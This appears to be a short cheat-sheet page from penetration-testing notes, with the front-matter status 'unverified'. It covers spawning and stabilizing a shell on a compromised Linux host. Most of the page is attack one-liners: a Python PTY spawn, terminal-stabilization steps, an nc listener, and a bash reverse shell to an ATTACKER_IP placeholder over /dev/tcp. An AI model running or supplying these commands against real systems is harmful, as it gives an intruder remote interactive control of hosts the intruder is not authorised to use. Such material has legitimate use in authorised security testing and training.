---
title: Spawn and stabilize a shell
description: Upgrade a raw shell to a PTY and catch a reverse shell on Linux.
status: unverified
origin: privilege-escalation/linux-privesc.md §13
related:
  - post-exploitation/shells
---

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# then: Ctrl-Z ;  stty raw -echo; fg ;  export TERM=xterm
script -qc /bin/bash /dev/null
# Reverse shell (listener: attacker$ nc -lvnp 443)
bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1
# others: busybox nc / mkfifo / socat / python / perl — see Post-exploitation › Shells
```

More one-liners (busybox nc, mkfifo, socat, python, perl) are on the
post-exploitation [Shells](../post-exploitation/shells.md) page.
